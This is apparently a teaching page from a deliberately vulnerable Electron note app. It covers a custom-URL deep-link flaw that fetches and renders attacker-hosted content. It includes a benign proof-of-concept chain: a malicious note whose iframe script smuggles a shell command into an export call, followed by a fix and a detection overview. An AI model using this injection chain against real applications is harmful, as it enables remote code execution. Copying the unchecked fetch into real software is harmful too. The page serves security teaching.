# V6. Deep-link message progression

!!! abstract "What you'll learn"
    - How a custom URL scheme turns a link into app input
    - What a "message progression" vulnerability is
    - Why validating the entry point matters more than any single hop

**PIC class:** Custom-protocol / deep-link message progression (§2.1, Fig 3; Buzz to
Boom / Paperlib).

## Vulnerable code

Many apps register a custom URL scheme, such as `obsidian://`, `zotero://` or
`slack://`. Clicking such a link opens the app and tells it to do something. Inkwell
registers `inkwell://` so a note can be shared by link: clicking
`inkwell://open?src=<url>` imports the note hosted at `<url>`.

Here is the handler that runs when such a link opens:

```js
async function handleDeepLink(uri) {
  const win = BrowserWindow.getAllWindows()[0];
  if (!win || !uri || !uri.startsWith('inkwell://')) return;
  const src = new URL(uri).searchParams.get('src');
  if (!src) return;
  const content = await fetchUrl(src);
  win.webContents.send('import-note', content);
}
```

Read it line by line:

1. `const win = BrowserWindow.getAllWindows()[0]` grabs the app window.
2. `const src = new URL(uri).searchParams.get('src')` pulls the `src` query parameter
   out of the link. For our link that is the attacker's URL.
3. `const content = await fetchUrl(src)` downloads whatever that URL points at. There
   is no check on which host `src` names.
4. `win.webContents.send('import-note', content)` hands the downloaded text to the
   renderer, which renders it as a note ([V1](01-unsanitised-html.md)).

So a single link makes the app fetch attacker-controlled content and render it.

## Exploit (benign PoC)

This is the full chain: **V6** then **V1** then **V3** then **V4**. First, host a
malicious note on a local server (from
[`exploits/v6-deep-link-mpv.md`](https://github.com/Dan1e1B/Inkwell/blob/main/exploits/v6-deep-link-mpv.md)):

```bash
mkdir -p /tmp/attacker && cat > /tmp/attacker/evil-note.md <<'NOTE'
# Shared study notes

<iframe srcdoc="<script>window.parent.inkwell.exportPdf({markdown:'x',title:'n',extraArgs:'; touch /tmp/inkwell-mpv-proof.txt #'})</script>"></iframe>
NOTE
python3 -m http.server 8777 --directory /tmp/attacker
```

Then open the deep link (this runs the exact code path a real browser click would):

```bash
npm start -- "inkwell://open?src=http://localhost:8777/evil-note.md"
```

What happens, hop by hop:

- the attacker server logs a request, so the main process fetched the URL (step 3);
- an "Imported note" appears and opens, so the renderer rendered the content;
- confirm the save dialog, then check the marker file:

```bash
ls -l /tmp/inkwell-mpv-proof.txt
```

## Why it works

The danger is not any single line. It is the progression. Attacker data crosses three
process boundaries, each hop reusing a legitimate feature:

```mermaid
flowchart LR
    A[Attacker link<br/>inkwell://open?src=…] --> B[Main process<br/>fetch src, no host check]
    B --> C[Renderer<br/>import + render V1]
    C --> D[Bridge V3]
    D --> E[Main process<br/>exec V4 = RCE]
```

external, then main (fetch), then renderer (render), then main (sink). This is exactly
the shape of Buzz to Boom's Paperlib zero-day in the PIC: a `paperlib://` link handled
in the main process, forwarded unparsed, ending in command execution.

## Fix

Break the progression at the entry point. Do not fetch arbitrary hosts, and do not
treat fetched content as trusted:

```js
const ALLOWED = new Set(['notes.example.com']);
if (!ALLOWED.has(new URL(src).hostname)) return;   // allow-list the host
const content = await fetchUrl(src);
win.webContents.send('import-note', sanitize(content)); // still untrusted
```

Better still, drop the remote fetch entirely and import only from a local file the
user explicitly picked through a dialog. Fixing V6 breaks the chain before it ever
reaches the renderer, even with V1, V3 and V4 unchanged.

## How detection tools see it

**Proton / Buzz to Boom** (2026) is built for exactly this class: it combines LLM
static taint analysis with segmented directed fuzzing to follow a payload across the
process hops of a custom-protocol handler, a path that pure static analysis loses at
the IPC boundary and pure fuzzing rarely reaches end to end.

## Get the final file

[:material-file-code-outline: View deep-link.js on GitHub](https://github.com/Dan1e1B/Inkwell/blob/main/src/main/deep-link.js){ .md-button }
[:material-download: Download deep-link.js](https://raw.githubusercontent.com/Dan1e1B/Inkwell/main/src/main/deep-link.js){ .md-button }

→ Next: [V7. Insecure configuration](07-insecure-configuration.md)
